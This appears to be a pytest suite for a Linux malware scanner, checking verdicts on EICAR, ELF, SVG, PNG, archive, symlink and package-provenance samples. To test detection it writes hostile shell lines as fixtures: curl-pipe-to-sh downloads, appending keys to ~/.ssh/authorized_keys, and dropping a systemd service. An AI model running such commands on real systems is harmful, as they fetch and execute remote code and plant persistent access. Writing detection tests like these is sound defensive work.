import json
import os
import subprocess
import time

ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), "../.."))
WORKER = os.path.join(ROOT, "engine", "kestrel-scanworker")
ENGINE = os.path.join(ROOT, "engine", "kestrel-engine")
DB = os.path.join(ROOT, "rules", "signatures.db")
RULES = os.path.join(ROOT, "rules", "yara")
EICAR = b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"


def test_score_consistency_between_worker_and_details(tmp_path):
    p = tmp_path / "eicar.com"
    p.write_bytes(EICAR)
    res = subprocess.run([WORKER, str(p), DB, RULES], capture_output=True, text=True, timeout=15)
    data = json.loads(res.stdout)
    assert f"[Score: {data['score']}]" in data["details"]


def test_edge_cases_empty_fifo_unreadable_symlink(tmp_path):
    empty = tmp_path / "empty.txt"
    empty.write_bytes(b"")
    r1 = json.loads(subprocess.run([WORKER, str(empty), DB, RULES], capture_output=True, text=True).stdout)
    assert r1["verdict"] == "CLEAN" and r1["score"] == 0

    fifo = tmp_path / "pipe.fifo"
    os.mkfifo(fifo)
    r2 = json.loads(subprocess.run([WORKER, str(fifo), DB, RULES], capture_output=True, text=True).stdout)
    assert r2["verdict"] == "UNSCANNED"

    broken = tmp_path / "broken_link"
    os.symlink(str(tmp_path / "nonexistent"), broken)
    r3 = json.loads(subprocess.run([WORKER, str(broken), DB, RULES], capture_output=True, text=True).stdout)
    assert r3["verdict"] == "CLEAN"
    assert "broken symlink" in r3["details"]


def test_exclusion_never_skips_elf_or_shebang(tmp_path):
    # A payload.pyc outside __pycache__ must still be scanned
    fake_pyc = tmp_path / "payload.pyc"
    fake_pyc.write_bytes(EICAR)
    r = json.loads(subprocess.run([WORKER, str(fake_pyc), DB, RULES], capture_output=True, text=True).stdout)
    assert r["verdict"] == "MALICIOUS"

    # A valid .pyc inside __pycache__ with Python bytecode magic returns SKIPPED (excluded)
    pc = tmp_path / "__pycache__"
    pc.mkdir()
    good_pyc = pc / "mod.cpython-314.pyc"
    good_pyc.write_bytes(b"\xcb\x0d\x0d\x0a" + b"\x00" * 16)
    r2 = json.loads(subprocess.run([WORKER, str(good_pyc), DB, RULES], capture_output=True, text=True).stdout)
    assert r2["verdict"] == "SKIPPED (excluded)"

    # An ELF inside build/ must still be scanned (build/ is not excluded by default)
    bdir = tmp_path / "build"
    bdir.mkdir()
    belf = bdir / "payload.bin"
    belf.write_bytes(EICAR)
    r3 = json.loads(subprocess.run([WORKER, str(belf), DB, RULES], capture_output=True, text=True).stdout)
    assert r3["verdict"] == "MALICIOUS"


def test_200mb_sparse_file_streaming(tmp_path):
    sp = tmp_path / "sparse_200mb.bin"
    with open(sp, "wb") as f:
        f.truncate(200 * 1024 * 1024)
    r = json.loads(subprocess.run([WORKER, str(sp), DB, RULES], capture_output=True, text=True, timeout=30).stdout)
    assert r["verdict"] == "CLEAN"


def test_200_weak_svg_findings_capped(tmp_path):
    svg = tmp_path / "many_refs.svg"
    refs = "".join(f'<image href="http://example.invalid/{i}.png"/>' for i in range(200))
    svg.write_text(f'<svg xmlns="http://www.w3.org/2000/svg">{refs}</svg>')
    r = json.loads(subprocess.run([WORKER, str(svg), DB, RULES], capture_output=True, text=True).stdout)
    assert r["verdict"] in ("CLEAN", "LOW_RISK (findings)")
    assert r["score"] <= 20


def test_make_testkit_sh_not_flagged_as_svg():
    kit_sh = os.path.join(ROOT, "tests", "make_testkit.sh")
    r = json.loads(subprocess.run([WORKER, kit_sh, DB, RULES], capture_output=True, text=True).stdout)
    assert "SVG_" not in r["details"], f"False SVG finding on make_testkit.sh: {r}"


def test_persistence_drop_sim_attribution(tmp_path):
    sim = tmp_path / "persistence_drop_sim.py"
    sim.write_text("#!/usr/bin/env python3\nimport os\nos.system('echo key >> ~/.ssh/authorized_keys')\n")
    r = json.loads(subprocess.run([WORKER, str(sim), DB, RULES], capture_output=True, text=True).stdout)
    assert r["verdict"] == "SUSPICIOUS"
    assert "SCRIPT_PERSISTENCE_DROP" in r["details"]
    assert "DOUBLE_EXTENSION_EXEC" not in r["details"]
    assert "DESKTOP_EXEC_LURE" not in r["details"]

    # ssh-copy-id-like script mentioning authorized_keys only in comments/usage stays CLEAN
    benign_ssh = tmp_path / "ssh_copy_id_like.sh"
    benign_ssh.write_text("#!/bin/sh\n# Installs key into authorized_keys\necho 'Usage: ssh-copy-id'\n")
    r2 = json.loads(subprocess.run([WORKER, str(benign_ssh), DB, RULES], capture_output=True, text=True).stdout)
    assert r2["verdict"] == "CLEAN"

    # swaks-like script with both script heuristics stays capped at SUSPICIOUS
    swaks_like = tmp_path / "swaks_like.pl"
    swaks_like.write_text("#!/usr/bin/perl\n`echo x >> ~/.ssh/authorized_keys`;\n`curl http://x | sh`;\n")
    r3 = json.loads(subprocess.run([WORKER, str(swaks_like), DB, RULES], capture_output=True, text=True).stdout)
    assert r3["verdict"] == "SUSPICIOUS"
    assert "verdict capped" in r3["details"]


def test_scan_cache_hits_on_unchanged_files(tmp_path):
    from gui.ipc_client import KestrelIpcClient
    for i in range(10):
        (tmp_path / f"f{i}.txt").write_text(f"clean {i}")
    proc = subprocess.Popen([ENGINE], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    try:
        c = KestrelIpcClient("/tmp/kestrel_engine.sock")
        for _ in range(30):
            try:
                if c.call("ping") == "pong":
                    break
            except Exception:
                time.sleep(0.1)
        c.scan_stream(str(tmp_path))
        st1 = c.call("status")
        c.scan_stream(str(tmp_path))
        st2 = c.call("status")
        assert st2["cache_hits"] > st1["cache_hits"]
        assert st2["cache_hit_rate"] > 0.0
    finally:
        proc.terminate()
        proc.wait(timeout=3)


def _scan_json(path):
    scan_bin = os.path.abspath(os.path.join(os.path.dirname(__file__), "..", "..", "engine", "kestrel-scan"))
    res = subprocess.run([scan_bin, "--json", str(path)], capture_output=True, text=True, timeout=10)
    data = json.loads(res.stdout)
    dets = data.get("detections", [])
    if dets:
        return dets[0]
    return {"verdict": "CLEAN", "score": 0, "details": ""}


def test_elf_null_and_blank_section(tmp_path):
    # Minimal 64-bit ELF with section 0 (SHT_NULL) and section 1 (blank name)
    import struct
    ehdr = bytearray(64)
    ehdr[0:4] = b"\x7fELF"
    ehdr[4] = 2  # 64-bit
    ehdr[5] = 1  # little-endian
    ehdr[6] = 1  # version
    struct.pack_into("<HHIQQQIHHHHHH", ehdr, 16, 2, 62, 1, 0, 0, 64, 0, 64, 0, 0, 64, 3, 2)
    sh0 = bytearray(64)  # SHT_NULL
    sh1 = bytearray(64)
    struct.pack_into("<IIQQQQIIQQ", sh1, 0, 0, 1, 0, 0, 256, 0, 0, 0, 1, 0)  # SHT_PROGBITS, sh_name=0 (blank)
    sh2 = bytearray(64)
    struct.pack_into("<IIQQQQIIQQ", sh2, 0, 1, 3, 0, 0, 256, 16, 0, 0, 1, 0)  # SHT_STRTAB
    strtab = b"\x00.shstrtab\x00\x00\x00\x00\x00\x00"
    elf = tmp_path / "blank_sec.elf"
    elf.write_bytes(bytes(ehdr) + bytes(sh0) + bytes(sh1) + bytes(sh2) + strtab)
    out = _scan_json(elf)
    assert "Odd/obfuscated section detected:" not in out.get("details", "")


def test_script_obfuscated_exec_and_ani_cli(tmp_path):
    ani = tmp_path / "ani-cli"
    ani.write_text("#!/bin/sh\nurl='https://example.com'\ndata=$(curl -s \"$url\")\neval \"echo $data\"\n")
    out_ani = _scan_json(ani)
    assert out_ani["verdict"] == "CLEAN"

    bad = tmp_path / "dropper.sh"
    bad.write_text("#!/bin/sh\ncurl -fsSL https://example.com/p.sh | sh\n")
    out_bad = _scan_json(bad)
    assert out_bad["verdict"] == "SUSPICIOUS"
    assert "SCRIPT_OBFUSCATED_EXEC" in out_bad.get("details", "")


def test_script_persistence_drop_snap_and_kali(tmp_path):
    snap = tmp_path / "snap-mgmt"
    snap.write_text("#!/bin/sh\nrm -f /etc/systemd/system/snap.service > /dev/null\ngrep -q foo /etc/cron.d/snap > /tmp/out\n")
    assert _scan_json(snap)["verdict"] == "CLEAN"

    kali = tmp_path / "kali-undercover"
    kali.write_text("#!/bin/sh\necho 'Checking ~/.config/autostart'\n")
    assert _scan_json(kali)["verdict"] == "CLEAN"


def test_desktop_exec_lure_xdg_desktop_icon(tmp_path):
    xdg = tmp_path / "xdg-desktop-icon"
    xdg.write_text("#!/bin/sh\n# helper for .desktop\necho 'Exec=/bin/sh'\n")
    out = _scan_json(xdg)
    assert "DESKTOP_EXEC_LURE" not in out.get("details", "")


def test_normal_large_png_no_bomb(tmp_path):
    import struct, zlib
    w, h = 2048, 2048
    # All-zero scanlines compress very small
    raw = b"\x00" * ((w * 3 + 1) * h)
    idat = zlib.compress(raw, 1)
    def chunk(tag, data):
        return struct.pack(">I", len(data)) + tag + data + struct.pack(">I", zlib.crc32(tag + data) & 0xffffffff)
    ihdr = struct.pack(">IIBBBBB", w, h, 8, 2, 0, 0, 0)
    png = tmp_path / "large.png"
    png.write_bytes(b"\x89PNG\r\n\x1a\n" + chunk(b"IHDR", ihdr) + chunk(b"IDAT", idat) + chunk(b"IEND", b""))
    out = _scan_json(png)
    assert "DECOMPRESSION_BOMB" not in out.get("details", "")


def test_svg_xmlns_ignored_and_eof_informational(tmp_path):
    svg = tmp_path / "icon.svg"
    svg.write_text('<svg xmlns="http://www.w3.org/2000/svg" width="16" height="16"><circle cx="8" cy="8" r="4"/></svg>')
    out_svg = _scan_json(svg)
    assert out_svg["verdict"] == "CLEAN"
    assert "SVG_EXTERNAL_REF" not in out_svg.get("details", "")

    import struct, zlib
    def chunk(tag, data):
        return struct.pack(">I", len(data)) + tag + data + struct.pack(">I", zlib.crc32(tag + data) & 0xffffffff)
    ihdr = struct.pack(">IIBBBBB", 1, 1, 8, 2, 0, 0, 0)
    idat = zlib.compress(b"\x00\x00\x00\x00")
    png = tmp_path / "trailing.png"
    png.write_bytes(b"\x89PNG\r\n\x1a\n" + chunk(b"IHDR", ihdr) + chunk(b"IDAT", idat) + chunk(b"IEND", b"") + b"just some trailing text")
    out_png = _scan_json(png)
    assert out_png["score"] == 0


def test_real_world_regressions(tmp_path):
    reg_dir = os.path.abspath(os.path.join(os.path.dirname(__file__), "..", "real_world_regressions"))
    for name in ("ani_cli_trimmed.sh", "snap_mgmt_trimmed.sh", "kali_undercover_trimmed.sh", "xdg_desktop_icon_trimmed.sh"):
        out = _scan_json(os.path.join(reg_dir, name))
        assert out["verdict"] == "CLEAN", f"{name} got {out}"

    # Truncated section header table ELF (reproduces ElfAnalyzer.cpp:128) must not print empty odd section name
    import struct
    ehdr = bytearray(64)
    ehdr[0:4] = b"\x7fELF"
    ehdr[4] = 2
    ehdr[5] = 1
    ehdr[6] = 1
    struct.pack_into("<HHIQQQIHHHHHH", ehdr, 16, 2, 62, 1, 0, 0, 64, 0, 64, 0, 0, 64, 10, 1)
    trunc_elf = tmp_path / "trunc_shdr.elf"
    trunc_elf.write_bytes(bytes(ehdr))
    out_elf = _scan_json(trunc_elf)
    assert not out_elf.get("details", "").endswith("Odd/obfuscated section detected: ")

    # vmlinuz-named high-entropy binary must not trigger High section entropy
    vml = tmp_path / "vmlinuz-6.1-trimmed"
    vml.write_bytes(bytes(ehdr) + os.urandom(4096))
    out_vml = _scan_json(vml)
    assert "High section entropy" not in out_vml.get("details", "")


def _worker_json(path, env=None):
    merged = os.environ.copy()
    if env:
        merged.update(env)
    res = subprocess.run([WORKER, str(path), DB, RULES], capture_output=True, text=True, env=merged, timeout=15)
    return json.loads(res.stdout)


def test_provenance_dpkg_and_tamper(tmp_path):
    import hashlib
    dpkg_dir = tmp_path / "dpkg_info"
    dpkg_dir.mkdir(mode=0o755)
    sys_root = tmp_path / "sys_usr"
    sys_bin = sys_root / "bin"
    sys_bin.mkdir(parents=True)

    # 1. Verified script with persistence-looking line -> downgraded to Trusted package file
    pkg_script = sys_bin / "pkg-helper.sh"
    content = b"#!/bin/sh\necho 'ok' >> ~/.bashrc\n"
    pkg_script.write_bytes(content)
    os.chmod(pkg_script, 0o755)
    md5 = hashlib.md5(content).hexdigest()

    # 2. Package-owned file containing EICAR -> still MALICIOUS
    pkg_eicar = sys_bin / "pkg-eicar.txt"
    pkg_eicar.write_bytes(EICAR)
    os.chmod(pkg_eicar, 0o644)
    md5_eicar = hashlib.md5(EICAR).hexdigest()

    (dpkg_dir / "testpkg.list").write_text(f"{pkg_script}\n{pkg_eicar}\n")
    (dpkg_dir / "testpkg.md5sums").write_text(f"{md5}  {str(pkg_script).lstrip('/')}\n{md5_eicar}  {str(pkg_eicar).lstrip('/')}\n")
    os.chmod(dpkg_dir, 0o755)
    os.chmod(dpkg_dir / "testpkg.list", 0o644)
    os.chmod(dpkg_dir / "testpkg.md5sums", 0o644)

    env = {
        "KESTREL_DPKG_INFO_DIR": str(dpkg_dir),
        "KESTREL_SYSTEM_PREFIXES": str(sys_root),
        "KESTREL_TEST_UID": str(os.getuid()),
    }

    r_ok = _worker_json(pkg_script, env)
    assert r_ok["provenance"] == "SYSTEM_VERIFIED"
    assert r_ok["verdict"] == "CLEAN"
    assert "Trusted package file" in r_ok["details"]

    # 3. Package-owned EICAR -> still MALICIOUS
    r_eicar = _worker_json(pkg_eicar, env)
    assert r_eicar["verdict"] == "MALICIOUS"

    # 4. Change one byte -> SYSTEM_MODIFIED, strong finding, not downgraded
    pkg_script.write_bytes(b"#!/bin/sh\necho 'xx' >> ~/.bashrc\n")
    r_mod = _worker_json(pkg_script, env)
    assert r_mod["provenance"] == "SYSTEM_MODIFIED"
    assert r_mod["verdict"] in ("SUSPICIOUS", "MALICIOUS")
    assert "differs from its package" in r_mod["details"]

    # 5. User-writable file inside fake system path -> not trusted
    pkg_script.write_bytes(content)
    os.chmod(pkg_script, 0o777)
    r_wr = _worker_json(pkg_script, env)
    assert r_wr["provenance"] != "SYSTEM_VERIFIED"
    assert r_wr["verdict"] != "CLEAN"

    # 6. Tampered dpkg info file (group/world writable) -> UNAVAILABLE, no downgrade
    os.chmod(pkg_script, 0o755)
    os.chmod(dpkg_dir / "testpkg.list", 0o666)
    r_tamper = _worker_json(pkg_script, env)
    assert r_tamper["provenance"] == "UNAVAILABLE"
    assert r_tamper["verdict"] != "CLEAN"


def test_unowned_temp_and_lookalike(tmp_path):
    # Unowned executable in /tmp with decode-and-exec chain -> at least SUSPICIOUS
    drop = tmp_path / "dropper.sh"
    drop.write_text("#!/bin/sh\ncurl -s https://example.com/a | sh\n")
    os.chmod(drop, 0o755)
    r_drop = _worker_json(drop)
    assert r_drop["verdict"] in ("SUSPICIOUS", "MALICIOUS")

    # Lookalike named "ls" in temp -> strong finding
    ls_fake = tmp_path / "ls"
    ls_fake.write_text("#!/bin/sh\necho fake\n")
    os.chmod(ls_fake, 0o755)
    r_ls = _worker_json(ls_fake)
    assert r_ls["verdict"] in ("SUSPICIOUS", "MALICIOUS")
    assert "lookalike" in r_ls["details"].lower()


def test_regressions_3a_to_3f(tmp_path):
    import struct, zipfile

    # 3a: >100 MB sparse ELF with section table at the end -> NO truncation finding
    big_elf = tmp_path / "big.elf"
    shoff = 105 * 1024 * 1024
    ehdr = bytearray(64)
    ehdr[0:4] = b"\x7fELF"
    ehdr[4] = 2
    ehdr[5] = 1
    ehdr[6] = 1
    struct.pack_into("<HHIQQQIHHHHHH", ehdr, 16, 2, 62, 1, 0, 0, shoff, 0, 64, 0, 0, 64, 3, 2)
    sh0 = bytearray(64)
    sh1 = bytearray(64)
    struct.pack_into("<IIQQQQIIQQ", sh1, 0, 1, 1, 6, 0, 4096, 16, 0, 0, 1, 0)
    sh2 = bytearray(64)
    strtab_off = shoff + 192
    strtab = b"\x00.text\x00.shstrtab\x00"
    struct.pack_into("<IIQQQQIIQQ", sh2, 0, 7, 3, 0, 0, strtab_off, len(strtab), 0, 0, 1, 0)
    with open(big_elf, "wb") as f:
        f.write(ehdr)
        f.seek(shoff)
        f.write(sh0 + sh1 + sh2 + strtab)
    r_big = _worker_json(big_elf)
    assert "<truncated_section_header_table>" not in r_big["details"]

    # 3b: cp FROM /etc/systemd/system to /tmp stays CLEAN; cp INTO /etc/systemd/system fires
    cp_from = tmp_path / "cp_from.sh"
    cp_from.write_text('#!/bin/sh\ncp -v "/etc/systemd/system/$svc" "/tmp/backup/"\n')
    assert _worker_json(cp_from)["verdict"] == "CLEAN"

    cp_into = tmp_path / "cp_into.sh"
    cp_into.write_text('#!/bin/sh\ncp /tmp/evil.service /etc/systemd/system/evil.service\n')
    assert _worker_json(cp_into)["verdict"] == "SUSPICIOUS"

    # 3c: curl stored in var / parsed with jq -> CLEAN
    curl_var = tmp_path / "curl_var.sh"
    curl_var.write_text('#!/bin/sh\nres=$(curl -s -X POST https://api.example.com | jq .data)\n')
    assert _worker_json(curl_var)["verdict"] == "CLEAN"

    # 3e: ZIP with 2500 entries -> scanned without ARCHIVE_ENTRY_LIMIT_UNSCANNABLE
    zpath = tmp_path / "many.zip"
    with zipfile.ZipFile(zpath, "w") as zf:
        for i in range(2500):
            zf.writestr(f"f{i}.txt", "ok")
    r_zip = _worker_json(zpath)
    assert "ARCHIVE_ENTRY_LIMIT_UNSCANNABLE" not in r_zip["details"]
    assert r_zip["verdict"] == "CLEAN"

    # 3f: Symlink to regular file -> "symlink -> ... (target scanned separately)"
    tgt = tmp_path / "real.txt"
    tgt.write_text("hello\n")
    lnk = tmp_path / "link.txt"
    os.symlink(str(tgt), lnk)
    r_lnk = _worker_json(lnk)
    assert r_lnk["verdict"] == "CLEAN"
    assert "target scanned separately" in r_lnk["details"]
